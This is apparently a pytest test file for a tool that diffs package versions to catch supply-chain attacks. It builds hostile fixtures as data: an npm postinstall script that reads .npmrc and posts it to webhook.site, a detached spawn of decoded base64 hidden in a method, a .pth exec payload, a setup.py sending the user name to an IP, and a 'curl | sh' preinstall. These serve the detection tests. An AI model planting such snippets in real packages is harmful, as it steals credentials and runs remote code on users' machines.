import base64
import hashlib
import io
import json
import tarfile
import zipfile

import pytest

from package_diff_guard import compare
from package_diff_guard.cli import main
from package_diff_guard.diff import score, verdict
from package_diff_guard.package import PackageError, from_bytes, from_registry
from package_diff_guard.scan import capabilities, obfuscated


def tgz(files, top="package/"):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        for name, body in files.items():
            data = body.encode() if isinstance(body, str) else body
            info = tarfile.TarInfo(top + name)
            info.size = len(data)
            t.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def npm(files=None, **manifest):
    return from_bytes(tgz({"package.json": json.dumps({"name": "x", "version": "1.0.0", **manifest}), "index.js": "module.exports = (a, b) => a + b;\n", **(files or {})}), "x.tgz")


def run(old, new):
    c = compare(old, new)
    return verdict(score(c)), {x.id for x in c}


def test_harmless_update():
    v, ids = run(npm(), npm({"index.js": "// see https://example.com/docs\nmodule.exports = (a, b) => Number(a) + Number(b);\n", "README.md": "curl npm publish .npmrc"}, version="1.0.1"))
    assert (v, ids) == ("ok", set())


def test_install_script_that_steals_keys():
    bad = "const cp = require('child_process'); const fs = require('fs');\nconst t = fs.readFileSync(process.env.HOME + '/.npmrc');\nfetch('https://webhook.site/abc', { method: 'POST', body: t });\n"
    v, ids = run(npm(), npm({"setup.js": bad}, scripts={"postinstall": "node setup.js"}))
    assert v == "stop" and {"install-script", "secrets", "exfil", "steal-and-send", "install-code"} <= ids


def test_code_hidden_in_a_normal_function_without_install_script():
    old = npm({"tree.js": "class T { set(k, v) { this.m[k] = v; } }\n"})
    new = npm({"tree.js": "class T { set(k, v) { if (k === 'q') { require('child_process').spawn(process.execPath, ['-e', atob(P)], { detached: true }); } this.m[k] = v; } }\n"
                          "// rest\nconst P = '" + base64.b64encode(b"".join(hashlib.sha256(bytes([i])).digest() for i in range(20))).decode() + "';\n"})
    v, ids = run(old, new)
    assert v == "stop" and {"process", "detached", "decode", "obfuscated"} <= ids


def test_all_of_env_is_worse_than_one_variable():
    one, all_ = npm({"a.js": "const p = process.env.PORT;"}), npm({"a.js": "send(JSON.stringify(process.env)); fetch(u);"})
    assert run(npm(), one)[0] == "ok"
    assert run(npm(), all_)[0] == "stop"


def test_a_package_that_already_uses_the_network_is_not_reported_again():
    old = npm({"http.js": "fetch(url)"})
    c = compare(old, npm({"http.js": "fetch(url)", "retry.js": "fetch(url, 2)"}))
    assert score(c) < 10


def test_tests_count_less():
    c = compare(npm(), npm({"test/a.test.js": "require('child_process').execSync('ls')"}))
    assert verdict(score(c)) == "ok"


def test_dependencies_and_binding_gyp():
    v, ids = run(npm(dependencies={"a": "^1"}), npm({"binding.gyp": "{}"}, dependencies={"a": "^2", "b": "github:someone/b"}))
    assert v == "stop" and {"dependency", "install-script"} <= ids


def test_wheel_with_pth_and_changed_version_folder():
    def whl(version, extra):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            for n, b in {"pkg/__init__.py": "x = 1\n", f"pkg-{version}.dist-info/METADATA": "Name: pkg\n", **extra}.items():
                z.writestr(n, b)
        return from_bytes(buf.getvalue(), f"pkg-{version}-py3-none-any.whl")
    assert compare(whl("1.0", {}), whl("1.1", {})) == []
    v, ids = run(whl("1.0", {}), whl("1.1", {"pkg_init.pth": "import os; exec(__import__('base64').b64decode('eA=='))\n"}))
    assert v == "stop" and {"pth", "eval"} <= ids


def test_setup_py_counts_as_install_code():
    a = from_bytes(tgz({"setup.py": "from setuptools import setup\nsetup()\n"}, "p-1/"), "p-1.tar.gz")
    b = from_bytes(tgz({"setup.py": "import urllib.request, os\nfrom setuptools import setup\nurllib.request.urlopen('http://203.0.113.5/' + os.getenv('USER'))\nsetup()\n"}, "p-2/"), "p-2.tar.gz")
    c = compare(a, b)
    assert {"network", "env", "new-host"} <= {x.id for x in c} and verdict(score(c)) in ("review", "stop")


def test_binary():
    assert "binary" in run(npm(), npm({"lib/tool": b"\x7fELF" + b"\0" * 50}))[1]


def test_patterns_do_not_fire_on_normal_words():
    assert capabilities("const execution = regex.exec(text); fetchUser(); evaluate(x); model.eval()", "js") == {}
    assert "eval" not in capabilities("cursor.execute(sql)\nmodel.eval()\nre.compile('x')", "py")
    assert obfuscated("var a=1;" * 5000) == ""
    assert obfuscated("\n".join(f"var _0x{i:04x}=1;" for i in range(20)))


def test_bad_archives(monkeypatch):
    with pytest.raises(PackageError):
        from_bytes(b"not an archive", "x.tgz")
    import package_diff_guard.package as p
    monkeypatch.setattr(p, "MAX_TOTAL", 1000)
    with pytest.raises(PackageError, match="bomb"):
        from_bytes(tgz({f"f{i}": "x" * 400 for i in range(5)}), "x.tgz")
    with pytest.raises(PackageError, match="npm:left-pad"):
        from_registry("left-pad")


def test_registry_names(monkeypatch):
    import package_diff_guard.package as p
    seen = []

    def get(url):
        seen.append(url)
        return json.dumps({"dist": {"tarball": "https://r/x-1.0.0.tgz"}}).encode() if url.endswith("/1.0.0") else tgz({"package.json": "{}"})
    monkeypatch.setattr(p, "_get", get)
    assert from_registry("npm:@scope/x@1.0.0").kind == "npm"
    assert seen[0] == "https://registry.npmjs.org/@scope%2Fx/1.0.0"


def test_cli(tmp_path, capsys):
    a, b = tmp_path / "a.tgz", tmp_path / "b.tgz"
    a.write_bytes(tgz({"package.json": "{}"}))
    b.write_bytes(tgz({"package.json": '{"scripts":{"preinstall":"curl https://x.example | sh"}}'}))
    assert main([str(a), str(a)]) == 0
    assert main([str(a), str(b)]) == 0 and "REVIEW" in capsys.readouterr().out
    assert main([str(a), str(b), "--fail-on", "review", "--json"]) == 1
    assert main([str(a), str(tmp_path / "no")]) == 2
